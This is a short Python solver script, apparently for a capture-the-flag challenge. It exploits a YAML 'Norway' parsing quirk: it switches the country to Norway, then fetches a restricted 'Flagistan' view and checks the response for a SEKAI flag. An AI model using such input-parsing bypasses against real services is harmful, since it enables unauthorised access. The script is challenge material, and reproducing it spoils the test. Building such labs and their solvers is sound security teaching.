#!/usr/bin/env python3
import re
import sys

import requests

url = sys.argv[1].rstrip("/")
session = requests.Session()
response = session.get(url + "/switch", params={"to": "Norway"}, allow_redirects=False, timeout=10)
assert response.status_code == 302, response.status_code
response = session.get(url + "/view", params={"country": "Flagistan"}, timeout=10)
response.raise_for_status()
match = re.fullmatch(r"SEKAI\{[0-9a-f]{32}\}", response.json()["msg"])
assert match, "YAML Norway bypass did not return a fresh flag"
print(match.group(0))
